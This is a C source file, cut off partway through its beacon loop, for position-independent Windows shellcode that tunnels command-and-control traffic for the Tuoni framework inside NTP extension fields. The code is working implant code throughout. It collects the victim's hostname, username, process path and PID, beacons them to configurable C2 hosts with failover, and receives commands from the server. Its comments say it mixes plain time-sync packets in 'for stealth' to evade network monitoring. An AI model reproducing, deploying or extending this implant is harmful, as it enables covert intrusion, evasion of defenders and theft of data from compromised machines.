/*
 * NTP Shellcode — position-independent, no imports.
 * Tunnels Tuoni C2 traffic inside NTP extension fields over UDP.
 * Uses chunked transfer to avoid IP fragmentation.
 * Mixes plain NTP packets with NTS-extension packets for stealth.
 */

#include "win_api.h"
#include "pipe_ipc.h"
#include "crypto.h"

/* sc_memcpy and sc_memset are defined in pipe_ipc.c (unity build) */

static int sc_ntp_memcmp(const void *a, const void *b, size_t n) {
    const uint8_t *p = (const uint8_t *)a, *q = (const uint8_t *)b;
    while (n--) { if (*p != *q) return *p - *q; p++; q++; }
    return 0;
}

/* ── SHA-256 ──────────────────────────────────────────────────── */

static const uint32_t sha_k[64] = {
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};

#define RR(x,n) (((x)>>(n))|((x)<<(32-(n))))

static void sha256(const uint8_t *data, size_t len, uint8_t out[32]) {
    uint32_t h[8] = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,
                     0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
    size_t pad_len = ((len + 8) / 64 + 1) * 64;
    uint8_t *msg = (uint8_t*)api.VirtualAlloc(0, pad_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!msg) return;
    sc_memset(msg, 0, pad_len);
    sc_memcpy(msg, data, len);
    msg[len] = 0x80;
    uint64_t bits = (uint64_t)len * 8;
    for (int i = 0; i < 8; i++) msg[pad_len-1-i] = (uint8_t)(bits >> (i*8));
    for (size_t off = 0; off < pad_len; off += 64) {
        uint32_t w[64];
        for (int i = 0; i < 16; i++)
            w[i] = ((uint32_t)msg[off+i*4]<<24)|((uint32_t)msg[off+i*4+1]<<16)|
                    ((uint32_t)msg[off+i*4+2]<<8)|msg[off+i*4+3];
        for (int i = 16; i < 64; i++) {
            uint32_t s0 = RR(w[i-15],7)^RR(w[i-15],18)^(w[i-15]>>3);
            uint32_t s1 = RR(w[i-2],17)^RR(w[i-2],19)^(w[i-2]>>10);
            w[i] = w[i-16]+s0+w[i-7]+s1;
        }
        uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
        for (int i = 0; i < 64; i++) {
            uint32_t S1=RR(e,6)^RR(e,11)^RR(e,25);
            uint32_t ch=(e&f)^((~e)&g);
            uint32_t t1=hh+S1+ch+sha_k[i]+w[i];
            uint32_t S0=RR(a,2)^RR(a,13)^RR(a,22);
            uint32_t maj=(a&b)^(a&c)^(b&c);
            uint32_t t2=S0+maj;
            hh=g;g=f;f=e;e=d+t1;d=c;c=b;b=a;a=t1+t2;
        }
        h[0]+=a;h[1]+=b;h[2]+=c;h[3]+=d;h[4]+=e;h[5]+=f;h[6]+=g;h[7]+=hh;
    }
    api.VirtualFree(msg, 0, MEM_RELEASE);
    for (int i = 0; i < 8; i++) {
        out[i*4]=(h[i]>>24)&0xff; out[i*4+1]=(h[i]>>16)&0xff;
        out[i*4+2]=(h[i]>>8)&0xff; out[i*4+3]=h[i]&0xff;
    }
}

/* ── Crypto ───────────────────────────────────────────────────── */

static void derive_key(const uint8_t *psk, uint32_t psk_len, uint32_t token, uint8_t key[32]) {
    uint32_t buf_sz = psk_len + 4;
    uint8_t *buf = (uint8_t*)api.VirtualAlloc(0, buf_sz, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return;
    sc_memcpy(buf, psk, psk_len);
    buf[psk_len]   = token & 0xff;
    buf[psk_len+1] = (token>>8) & 0xff;
    buf[psk_len+2] = (token>>16) & 0xff;
    buf[psk_len+3] = (token>>24) & 0xff;
    sha256(buf, buf_sz, key);
    api.VirtualFree(buf, 0, MEM_RELEASE);
}

static void xor_crypt(uint8_t *data, size_t len, const uint8_t key[32]) {
    for (size_t i = 0; i < len; i++) data[i] ^= key[i % 32];
}

/* ── NTP Protocol ─────────────────────────────────────────────── */

#define NTP_HEADER_SIZE   48
#define EXT_TYPE_NTS      0x0304
#define SESSION_TOKEN_LEN 4
#define AEAD_NONCE_SIZE   24
#define AEAD_TAG_SIZE     16

/* Chunk header: [2-byte chunk_id][2-byte seq_no][1-byte orig_type][2-byte data_len] = 7 bytes */
#define CHUNK_HDR_SIZE    7
/* Max extension body ~1200 bytes.
 * XOR mode: overhead = session(4) + msg_type(1) = 5 bytes
 * AEAD mode: overhead = session(4) + nonce(24) + aeadLen(2) + msg_type(1) + tag(16) = 47 bytes
 * Use AEAD overhead as the conservative limit. */
#define MAX_EXT_BODY      1200
#define MAX_AEAD_PAYLOAD  (MAX_EXT_BODY - SESSION_TOKEN_LEN - AEAD_NONCE_SIZE - 2 - 1 - AEAD_TAG_SIZE)
#define MAX_CHUNK_DATA    (MAX_AEAD_PAYLOAD - CHUNK_HDR_SIZE)
#define CHUNK_THRESHOLD   MAX_AEAD_PAYLOAD

#define MSG_REGISTER   0x00
#define MSG_DATA_UP    0x01
#define MSG_DATA_DOWN  0x02
#define MSG_HEARTBEAT  0x03
#define MSG_ACK        0x04
#define MSG_CHUNK_START 0x05
#define MSG_CHUNK       0x06
#define MSG_CHUNK_END   0x07

#define MAX_HOSTS 8
#define MAX_HOST_LEN 128

typedef struct {
    char host[MAX_HOST_LEN];
    int port;
    uint8_t psk[64];
    uint32_t psk_len;
    int sleep_ms;
    int sleep_random_ms;
    int extension_ratio;
    char alt_hosts[MAX_HOSTS][MAX_HOST_LEN];
    int num_hosts;
    int current_host;
    int consecutive_failures;
} ntp_config_t;

static uint64_t current_ntp_timestamp(void) {
    sc_FILETIME ft;
    api.GetSystemTimeAsFileTime(&ft);
    uint64_t uli = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t epoch1900 = uli - 94354848000000000ULL;
    uint64_t sec = epoch1900 / 10000000ULL;
    uint64_t frac = (epoch1900 % 10000000ULL) * 429;
    return (sec << 32) | (frac & 0xFFFFFFFFULL);
}

static void build_ntp_header(uint8_t buf[NTP_HEADER_SIZE]) {
    sc_memset(buf, 0, NTP_HEADER_SIZE);
    buf[0] = (0 << 6) | (4 << 3) | 3; /* LI=0, VN=4, Mode=3 (client) */
    buf[2] = 6;
    buf[3] = 0xEC;
    uint64_t ts = current_ntp_timestamp();
    for (int i = 0; i < 8; i++) buf[40+i] = (ts >> (56 - i*8)) & 0xff;
}

/* ── Config parser ────────────────────────────────────────────── */

static int parse_config(const uint8_t *cfg, uint32_t cfg_len, ntp_config_t *out) {
    sc_memset(out, 0, sizeof(*out));
    out->port = 123;
    out->sleep_ms = 5000;
    out->sleep_random_ms = 5000;
    out->extension_ratio = 40;

    static const uint8_t cfg_mk_enc[8] = {0xE4,0xFE,0xFA,0xE9,0xEC,0xED,0xAA,0xAA};
    uint8_t cfg_mk[8];
    for (int k = 0; k < 8; k++) cfg_mk[k] = cfg_mk_enc[k] ^ 0xAA;

    int found = 0;
    uint32_t pos = 0;
    for (uint32_t i = 0; i + 8 <= cfg_len; i++) {
        if (sc_ntp_memcmp(cfg + i, cfg_mk, 8) == 0) { pos = i + 8; found = 1; break; }
    }
    if (!found || pos + 5 > cfg_len) return -1;
    pos++;
    uint32_t plen;
    sc_memcpy(&plen, cfg + pos, 4); pos += 4;
    uint32_t end = pos + plen;
    if (end > cfg_len) end = cfg_len;
    while (pos + 5 <= end) {
        uint8_t t = cfg[pos++];
        uint32_t l;
        sc_memcpy(&l, cfg + pos, 4); pos += 4;
        if (pos + l > end) break;
        switch (t) {
            case 0x01:
                if (l < sizeof(out->host)) { sc_memcpy(out->host, cfg+pos, l); out->host[l] = 0; }
                break;
            case 0x02:
                if (l == 4) sc_memcpy(&out->port, cfg+pos, 4);
                break;
            case 0x03:
                if (l <= sizeof(out->psk)) { sc_memcpy(out->psk, cfg+pos, l); out->psk_len = l; }
                break;
            case 0x04:
                if (l == 4) sc_memcpy(&out->sleep_ms, cfg+pos, 4);
                break;
            case 0x05:
                if (l == 4) sc_memcpy(&out->sleep_random_ms, cfg+pos, 4);
                break;
            case 0x06:
                if (l == 4) sc_memcpy(&out->extension_ratio, cfg+pos, 4);
                break;
            case 0x07: {
                uint32_t spos = 0;
                while (spos < l && out->num_hosts < MAX_HOSTS - 1) {
                    uint32_t start = spos;
                    while (spos < l && cfg[pos + spos] != ',') spos++;
                    uint32_t hlen = spos - start;
                    if (hlen > 0 && hlen < MAX_HOST_LEN) {
                        sc_memcpy(out->alt_hosts[out->num_hosts], cfg + pos + start, hlen);
                        out->alt_hosts[out->num_hosts][hlen] = 0;
                        out->num_hosts++;
                    }
                    if (spos < l) spos++;
                }
                break;
            }
        }
        pos += l;
    }
    if (out->host[0] != '\0' && out->num_hosts > 0) {
        for (int i = out->num_hosts; i > 0; i--)
            sc_memcpy(out->alt_hosts[i], out->alt_hosts[i-1], MAX_HOST_LEN);
        sc_memcpy(out->alt_hosts[0], out->host, MAX_HOST_LEN);
        out->num_hosts++;
    } else if (out->host[0] != '\0') {
        sc_memcpy(out->alt_hosts[0], out->host, MAX_HOST_LEN);
        out->num_hosts = 1;
    }
    out->current_host = 0;
    out->consecutive_failures = 0;
    return (out->host[0] != '\0') ? 0 : -1;
}

/* ── TLV helpers ──────────────────────────────────────────────── */

static const uint8_t *find_tlv_child(const uint8_t *data, uint32_t data_len,
                                      uint8_t child_type, uint32_t *child_len) {
    uint32_t off = 0;
    while (off + 5 <= data_len) {
        uint8_t t = data[off];
        uint32_t len;
        sc_memcpy(&len, data + off + 1, 4);
        off += 5;
        if (off + len > data_len) break;
        if (t == child_type) {
            *child_len = len;
            return data + off;
        }
        off += len;
    }
    return 0;
}

/* ── Self-gathered metadata (TLV 0xB0 format) ──────────────── */

static int gather_metadata(uint8_t **out_meta, uint32_t *out_len) {
    char hostname[64]; DWORD hlen = sizeof(hostname);
    char username[64]; DWORD ulen = sizeof(username);
    char procpath[260]; DWORD plen;

    sc_memset(hostname, 0, sizeof(hostname));
    sc_memset(username, 0, sizeof(username));
    sc_memset(procpath, 0, sizeof(procpath));

    if (!api.GetComputerNameA(hostname, &hlen)) { hostname[0]='?'; hlen=1; }
    if (!api.GetUserNameA(username, &ulen)) { username[0]='?'; ulen=1; }
    else { ulen--; }
    plen = api.GetModuleFileNameA(0, procpath, sizeof(procpath));
    if (plen == 0) { procpath[0]='?'; plen=1; }

    DWORD pid = api.GetCurrentProcessId();

    const char os_str[] = "Windows";
    uint32_t os_len = 7;
    const char arch_str[] = "x64";
    uint32_t arch_len = 3;

    uint8_t guid[16];
    sc_random_bytes(guid, 16);

    uint32_t children_len = 0;
    children_len += 5 + hlen;
    children_len += 5 + ulen;
    children_len += 5 + os_len;
    children_len += 5 + arch_len;
    children_len += 5 + 4;
    children_len += 5 + 16;
    children_len += 5 + plen;

    uint32_t total = 5 + children_len;
    uint8_t *meta = (uint8_t *)api.VirtualAlloc(0, total, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!meta) return -1;

    uint32_t off = 0;
    meta[off++] = 0xB0;
    sc_memcpy(meta + off, &children_len, 4); off += 4;

    meta[off++] = 0x31; sc_memcpy(meta+off, &hlen, 4); off += 4;
    sc_memcpy(meta+off, hostname, hlen); off += hlen;

    meta[off++] = 0x32; sc_memcpy(meta+off, &ulen, 4); off += 4;
    sc_memcpy(meta+off, username, ulen); off += ulen;

    meta[off++] = 0x33; sc_memcpy(meta+off, &os_len, 4); off += 4;
    sc_memcpy(meta+off, os_str, os_len); off += os_len;

    meta[off++] = 0x34; sc_memcpy(meta+off, &arch_len, 4); off += 4;
    sc_memcpy(meta+off, arch_str, arch_len); off += arch_len;

    uint32_t pid_len = 4;
    meta[off++] = 0x35; sc_memcpy(meta+off, &pid_len, 4); off += 4;
    sc_memcpy(meta+off, &pid, 4); off += 4;

    uint32_t guid_len = 16;
    meta[off++] = 0x37; sc_memcpy(meta+off, &guid_len, 4); off += 4;
    sc_memcpy(meta+off, guid, 16); off += 16;

    meta[off++] = 0x39; sc_memcpy(meta+off, &plen, 4); off += 4;
    sc_memcpy(meta+off, procpath, plen); off += plen;

    *out_meta = meta;
    *out_len = off;
    return 0;
}

/* ── Host failover ───────────────────────────────────────────── */

static void failover_next(ntp_config_t *cfg, sc_sockaddr_in *srv) {
    if (cfg->num_hosts <= 1) return;
    cfg->current_host = (cfg->current_host + 1) % cfg->num_hosts;
    srv->sin_addr = api.inet_addr(cfg->alt_hosts[cfg->current_host]);
}

/* ── NTP send/receive helpers ────────────────────────────────── */

typedef struct {
    uintptr_t sock;
    sc_sockaddr_in *srv;
    ntp_config_t *cfg;
    uint32_t session_token;
    uint8_t shared_secret[32];
    int has_shared_secret;
    uint64_t nonce_counter;
} ntp_ctx_t;

/* Send a plain NTP packet (no extension field) — looks like normal time sync */
static int ntp_send_plain(ntp_ctx_t *ctx) {
    uint8_t pkt[NTP_HEADER_SIZE];
    build_ntp_header(pkt);
    api.sendto(ctx->sock, (const char*)pkt, NTP_HEADER_SIZE, 0, ctx->srv, sizeof(sc_sockaddr_in));

    uint8_t recv_buf[512];
    sc_sockaddr_in from;
    int from_len = sizeof(from);
    int r = api.recvfrom(ctx->sock, (char*)recv_buf, sizeof(recv_buf), 0, &from, &from_len);
    if (r <= 0) {
        ctx->cfg->consecutive_failures++;
        if (ctx->cfg->consecutive_failures >= 3 && ctx->cfg->num_hosts > 1)
            failover_next(ctx->cfg, ctx->srv);
    } else {
        ctx->cfg->consecutive_failures = 0;
    }
    return 0;
}

/* Send an NTP packet with extension field carrying embedded data.
 * Uses XOR encryption for registration, XChaCha20-Poly1305 after key exchange.
 * Returns: pointer to received response payload (caller frees), or NULL.
 * Sets *out_rtype to the response message type, *out_rplen to payload length. */
static uint8_t *ntp_send_ext(ntp_ctx_t *ctx, uint8_t msg_type,
                              const uint8_t *payload, uint32_t payload_len,
                              uint8_t *out_rtype, int *out_rplen) {
    uint8_t *ext_body = 0;
    uint32_t ext_body_len = 0;

    if (ctx->has_shared_secret) {
        /* AEAD mode: [session_token:4][nonce:24][AEAD(msg_type + payload) + tag:16] */
        uint32_t pt_len = 1 + payload_len;
        uint8_t *plaintext = (uint8_t*)api.VirtualAlloc(0, pt_len + 1, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (!plaintext) return 0;
        plaintext[0] = msg_type;
        if (payload && payload_len > 0) sc_memcpy(plaintext + 1, payload, payload_len);

        uint8_t nonce[AEAD_NONCE_SIZE];
        sc_memset(nonce, 0, AEAD_NONCE_SIZE);
        /* Nonce = [counter:8][zeros:16] */
        for (int i = 0; i < 8; i++) nonce[i] = (uint8_t)(ctx->nonce_counter >> (i*8));
        ctx->nonce_counter += 2;

        /* AAD = session_token (4 bytes LE) */
        uint8_t aad[4];
        aad[0] = ctx->session_token & 0xff;
        aad[1] = (ctx->session_token >> 8) & 0xff;
        aad[2] = (ctx->session_token >> 16) & 0xff;
        aad[3] = (ctx->session_token >> 24) & 0xff;

        uint32_t ct_len = pt_len;
        uint8_t *ciphertext = (uint8_t*)api.VirtualAlloc(0, ct_len + 1, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        uint8_t tag[AEAD_TAG_SIZE];
        if (!ciphertext) { api.VirtualFree(plaintext, 0, MEM_RELEASE); return 0; }

        xchacha20_poly1305_encrypt(ctx->shared_secret, nonce, aad, 4,
                                    plaintext, pt_len, ciphertext, tag);
        api.VirtualFree(plaintext, 0, MEM_RELEASE);

        uint16_t aead_data_len = (uint16_t)(ct_len + AEAD_TAG_SIZE);
        ext_body_len = SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2 + ct_len + AEAD_TAG_SIZE;
        ext_body = (uint8_t*)api.VirtualAlloc(0, ext_body_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (!ext_body) { api.VirtualFree(ciphertext, 0, MEM_RELEASE); return 0; }

        sc_memcpy(ext_body, aad, 4);
        sc_memcpy(ext_body + 4, nonce, AEAD_NONCE_SIZE);
        ext_body[28] = aead_data_len & 0xff;
        ext_body[29] = (aead_data_len >> 8) & 0xff;
        sc_memcpy(ext_body + 30, ciphertext, ct_len);
        sc_memcpy(ext_body + 30 + ct_len, tag, AEAD_TAG_SIZE);
        api.VirtualFree(ciphertext, 0, MEM_RELEASE);
    } else {
        /* XOR mode (registration): [session_token:4][msg_type:1][XOR-encrypted payload] */
        uint32_t enc_len = payload_len;
        uint8_t *encrypted = 0;
        if (payload && payload_len > 0) {
            encrypted = (uint8_t*)api.VirtualAlloc(0, payload_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (encrypted) {
                sc_memcpy(encrypted, payload, payload_len);
                uint8_t key[32];
                derive_key(ctx->cfg->psk, ctx->cfg->psk_len, ctx->session_token, key);
                xor_crypt(encrypted, payload_len, key);
            }
        }

        ext_body_len = SESSION_TOKEN_LEN + 1 + enc_len;
        ext_body = (uint8_t*)api.VirtualAlloc(0, ext_body_len + 1, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (!ext_body) { if (encrypted) api.VirtualFree(encrypted, 0, MEM_RELEASE); return 0; }

        ext_body[0] = ctx->session_token & 0xff;
        ext_body[1] = (ctx->session_token >> 8) & 0xff;
        ext_body[2] = (ctx->session_token >> 16) & 0xff;
        ext_body[3] = (ctx->session_token >> 24) & 0xff;
        ext_body[4] = msg_type;
        if (encrypted && enc_len > 0) sc_memcpy(ext_body + 5, encrypted, enc_len);
        if (encrypted) api.VirtualFree(encrypted, 0, MEM_RELEASE);
    }

    /* Build extension field (4-byte header + body, padded to 4-byte boundary) */
    int padded = (ext_body_len + 4 + 3) & ~3;
    if (padded < 28) padded = 28;

    uint8_t *pkt = (uint8_t*)api.VirtualAlloc(0, NTP_HEADER_SIZE + padded,
        MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    if (!pkt) { api.VirtualFree(ext_body, 0, MEM_RELEASE); return 0; }

    build_ntp_header(pkt);
    uint8_t *ext = pkt + NTP_HEADER_SIZE;
    sc_memset(ext, 0, padded);
    ext[0] = (EXT_TYPE_NTS >> 8) & 0xff;
    ext[1] = EXT_TYPE_NTS & 0xff;
    ext[2] = (padded >> 8) & 0xff;
    ext[3] = padded & 0xff;
    sc_memcpy(ext + 4, ext_body, ext_body_len);

    uint32_t pkt_len = NTP_HEADER_SIZE + padded;
    api.sendto(ctx->sock, (const char*)pkt, pkt_len, 0, ctx->srv, sizeof(sc_sockaddr_in));
    api.VirtualFree(pkt, 0, MEM_RELEASE);
    api.VirtualFree(ext_body, 0, MEM_RELEASE);

    /* Receive response */
    uint8_t recv_buf[2048];
    sc_sockaddr_in from;
    int from_len = sizeof(from);
    int received = api.recvfrom(ctx->sock, (char*)recv_buf, sizeof(recv_buf), 0, &from, &from_len);

    if (out_rtype) *out_rtype = 0;
    if (out_rplen) *out_rplen = 0;

    if (received <= NTP_HEADER_SIZE + 8) {
        ctx->cfg->consecutive_failures++;
        if (ctx->cfg->consecutive_failures >= 3 && ctx->cfg->num_hosts > 1)
            failover_next(ctx->cfg, ctx->srv);
        return 0;
    }
    ctx->cfg->consecutive_failures = 0;

    uint8_t *rext = recv_buf + NTP_HEADER_SIZE;
    uint16_t etype = ((uint16_t)rext[0] << 8) | rext[1];
    uint16_t flen = ((uint16_t)rext[2] << 8) | rext[3];
    if (etype != EXT_TYPE_NTS || flen < 9 || flen > (uint16_t)(received - NTP_HEADER_SIZE))
        return 0;

    uint8_t *rbody = rext + 4;
    int rbody_len = flen - 4;

    if (ctx->has_shared_secret && rbody_len >= (int)(SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2 + 1 + AEAD_TAG_SIZE)) {
        /* AEAD decrypt response: [token:4][nonce:24][aeadLen:2][ct:N][tag:16] */
        uint8_t *rnonce = rbody + SESSION_TOKEN_LEN;
        uint16_t aead_len = (uint16_t)rbody[28] | ((uint16_t)rbody[29] << 8);
        uint8_t *rct = rbody + SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2;
        int rct_len = aead_len - AEAD_TAG_SIZE;
        uint8_t *rtag = rct + rct_len;

        if (rct_len < 1) return 0;

        uint8_t aad[4];
        sc_memcpy(aad, rbody, 4);

        uint8_t *rplain = (uint8_t*)api.VirtualAlloc(0, rct_len, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (!rplain) return 0;

        if (xchacha20_poly1305_decrypt(ctx->shared_secret, rnonce, aad, 4,
                                        rct, rct_len, rtag, rplain) != 0) {
            api.VirtualFree(rplain, 0, MEM_RELEASE);
            return 0;
        }

        uint8_t rtype = rplain[0];
        int rplen = rct_len - 1;
        if (out_rtype) *out_rtype = rtype;
        if (rplen > 0) {
            uint8_t *rpayload = (uint8_t*)api.VirtualAlloc(0, rplen, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (rpayload) {
                sc_memcpy(rpayload, rplain + 1, rplen);
                api.VirtualFree(rplain, 0, MEM_RELEASE);
                if (out_rplen) *out_rplen = rplen;
                return rpayload;
            }
        }
        api.VirtualFree(rplain, 0, MEM_RELEASE);
        return 0;
    } else {
        /* XOR decrypt response (registration phase) */
        uint8_t rtype = rbody[4];
        int rplen = rbody_len - 5;
        if (out_rtype) *out_rtype = rtype;
        if (rplen > 0) {
            uint8_t *rpayload = (uint8_t*)api.VirtualAlloc(0, rplen, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
            if (rpayload) {
                sc_memcpy(rpayload, rbody + 5, rplen);
                uint8_t rkey[32];
                derive_key(ctx->cfg->psk, ctx->cfg->psk_len, ctx->session_token, rkey);
                xor_crypt(rpayload, rplen, rkey);
                if (out_rplen) *out_rplen = rplen;
                return rpayload;
            }
        }
        return 0;
    }
}

/* Forward declarations for chunked send */
#define CHUNK_ASSEMBLY_MAX 131072
typedef struct {
    uint8_t *buf;
    uint32_t len;
    uint8_t orig_type;
    int active;
} chunk_state_t;

static void handle_server_response(pipe_ctx_t *pctx, int *registered,
                                    uint8_t rtype, int rplen, uint8_t *resp,
                                    chunk_state_t *cs);

static int ntp_send_chunked(ntp_ctx_t *ctx, uint8_t orig_msg_type,
                             const uint8_t *data, uint32_t data_len,
                             int *out_registered,
                             pipe_ctx_t *pctx, chunk_state_t *cs) {
    uint16_t chunk_id;
    sc_random_bytes((uint8_t*)&chunk_id, 2);

    uint32_t offset = 0;
    uint16_t seq_no = 0;
    while (offset < data_len) {
        uint32_t remaining = data_len - offset;
        uint32_t chunk_data_len = remaining > MAX_CHUNK_DATA ? MAX_CHUNK_DATA : remaining;
        int is_last = (offset + chunk_data_len >= data_len);
        int is_first = (seq_no == 0);

        /* Build chunk payload: [chunk_id:2][seq_no:2][orig_type:1][data_len:2][data...] */
        uint32_t chunk_payload_len = CHUNK_HDR_SIZE + chunk_data_len;
        uint8_t *chunk_payload = (uint8_t*)api.VirtualAlloc(0, chunk_payload_len,
            MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (!chunk_payload) return -1;

        chunk_payload[0] = (chunk_id >> 8) & 0xff;
        chunk_payload[1] = chunk_id & 0xff;
        chunk_payload[2] = (seq_no >> 8) & 0xff;
        chunk_payload[3] = seq_no & 0xff;
        chunk_payload[4] = orig_msg_type;
        chunk_payload[5] = (chunk_data_len >> 8) & 0xff;
        chunk_payload[6] = chunk_data_len & 0xff;
        sc_memcpy(chunk_payload + CHUNK_HDR_SIZE, data + offset, chunk_data_len);

        uint8_t chunk_type;
        if (is_first) chunk_type = MSG_CHUNK_START;
        else if (is_last) chunk_type = MSG_CHUNK_END;
        else chunk_type = MSG_CHUNK;

        uint8_t rtype = 0;
        int rplen = 0;
        uint8_t *resp = ntp_send_ext(ctx, chunk_type, chunk_payload, chunk_payload_len,
                                      &rtype, &rplen);

        api.VirtualFree(chunk_payload, 0, MEM_RELEASE);

        if (rtype == MSG_ACK && out_registered && !*out_registered) {
            *out_registered = 1;
        }
        if (is_last && pctx && cs) {
            handle_server_response(pctx, out_registered, rtype, rplen, resp, cs);
        }
        if (resp) api.VirtualFree(resp, 0, MEM_RELEASE);

        offset += chunk_data_len;
        seq_no++;

        /* Mix in a plain NTP packet between chunks for stealth
         * (not after the last chunk, and only sometimes) */
        if (!is_last && (seq_no % 2 == 0)) {
            ntp_send_plain(ctx);
            api.Sleep(50 + (seq_no * 17) % 150);
        } else {
            api.Sleep(20 + (seq_no * 13) % 80);
        }
    }
    return 0;
}

/* ── Chunk reassembly for server→agent direction ─────────────── */

static void handle_server_response(pipe_ctx_t *pctx, int *registered,
                                    uint8_t rtype, int rplen, uint8_t *resp,
                                    chunk_state_t *cs) {
    if (rtype == MSG_ACK && !*registered) *registered = 1;

    if (rtype == MSG_DATA_DOWN && rplen > 0 && resp) {
        if (!*registered) *registered = 1;
        pipe_deliver_server_data(pctx, resp, rplen);
        return;
    }

    if (rtype == MSG_CHUNK_START && rplen >= CHUNK_HDR_SIZE && resp) {
        uint16_t data_len = ((uint16_t)resp[5] << 8) | resp[6];
        uint32_t actual = data_len;
        if ((int)(CHUNK_HDR_SIZE + actual) > rplen) actual = rplen - CHUNK_HDR_SIZE;
        cs->orig_type = resp[4];
        cs->len = 0;
        cs->active = 1;
        if (cs->buf && actual > 0) {
            sc_memcpy(cs->buf, resp + CHUNK_HDR_SIZE, actual);
            cs->len = actual;
        }
        if (!*registered) *registered = 1;
        return;
    }

    if ((rtype == MSG_CHUNK || rtype == MSG_CHUNK_END)
        && rplen >= CHUNK_HDR_SIZE && resp && cs->active && cs->buf) {
        uint16_t data_len = ((uint16_t)resp[5] << 8) | resp[6];
        uint32_t actual = data_len;
        if ((int)(CHUNK_HDR_SIZE + actual) > rplen) actual = rplen - CHUNK_HDR_SIZE;
        if (cs->len + actual <= CHUNK_ASSEMBLY_MAX && actual > 0) {
            sc_memcpy(cs->buf + cs->len, resp + CHUNK_HDR_SIZE, actual);
            cs->len += actual;
        }

        if (rtype == MSG_CHUNK_END) {
            if (cs->orig_type == MSG_DATA_DOWN && cs->len > 0) {
                pipe_deliver_server_data(pctx, cs->buf, cs->len);
            }
            cs->len = 0;
            cs->active = 0;
        }
        if (!*registered) *registered = 1;
    }
}

/* ── NTP beacon loop ──────────────────────────────────────────── */

static void ntp_loop(pipe_ctx_t *pctx, ntp_config_t *cfg) {
    sc_WSADATA wsa;
    if (api.WSAStartup(0x0202, &wsa) != 0) return;

    uintptr_t sock = api.socket(SC_AF_INET, SC_SOCK_DGRAM, SC_IPPROTO_UDP);
    if (sock == SC_INVALID_SOCKET) return;

    sc_sockaddr_in srv;
    sc_memset(&srv, 0, sizeof(srv));
    srv.sin_family = SC_AF_INET;
    srv.sin_port = api.htons((uint16_t)cfg->port);
    srv.sin_addr = api.inet_addr(cfg->alt_hosts[0]);

    DWORD timeout = 10000;
    api.setsockopt(sock, SC_SOL_SOCKET, SC_SO_RCVTIMEO, (const char*)&timeout, sizeof(timeout));

    uint32_t session_token;
    sc_random_bytes((uint8_t*)&session_token, 4);
    int registered = 0;
    int cycle = 0;

    ntp_ctx_t ctx;
    ctx.sock = sock;
    ctx.srv = &srv;
    ctx.cfg = cfg;
    ctx.session_token = session_token;
    ctx.has_shared_secret = 0;
    ctx.nonce_counter = 0;
    sc_memset(ctx.shared_secret, 0, 32);

    /* Chunk assembly buffer for server→agent chunked commands */
    chunk_state_t cs;
    cs.buf = (uint8_t*)api.VirtualAlloc(0, CHUNK_ASSEMBLY_MAX, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
    cs.len = 0;
    cs.orig_type = 0;
    cs.active = 0;

    /* Generate X25519 keypair for key exchange */
    uint8_t agent_priv[32], agent_pub[32];
    sc_random_bytes(agent_priv, 32);
    x25519_scalarmult_base(agent_pub, agent_priv);

    /* Get native pipe metadata (contains RSA key for readMetadata) */
    uint8_t *native_meta = 0; uint32_t native_meta_len = 0;
    pipe_request_metadata_timed(pctx, &native_meta, &native_meta_len, 10000);

    /* Keepalive */
    { uint8_t *ka=0; uint32_t kl=0; pipe_request_result(pctx, &ka, &kl); if(ka) api.VirtualFree(ka,0,MEM_RELEASE); }

    /* Self-gathered metadata as fallback */
    uint8_t *self_meta = 0; uint32_t self_meta_len = 0;
    if (!native_meta || native_meta_len == 0) {
        gather_metadata(&self_meta, &self_meta_len);
    }

    /* Cache metadata from the initial pipe call —
       pipe_request_metadata is called ONCE, then only pipe_request_result in loop */
    uint8_t *cached_meta = native_meta;
    uint32_t cached_meta_len = native_meta_len;

    while (1) {
        /* Only poll for results — metadata is cached from registration */
        uint8_t *data_out = 0; uint32_t data_out_len = 0;
        if (pipe_request_result(pctx, &data_out, &data_out_len) != 0) break;

        /* Use cached metadata for all sends */
        uint8_t *metadata = 0; uint32_t meta_len = 0;
        if (cached_meta && cached_meta_len > 0) {
            meta_len = cached_meta_len;
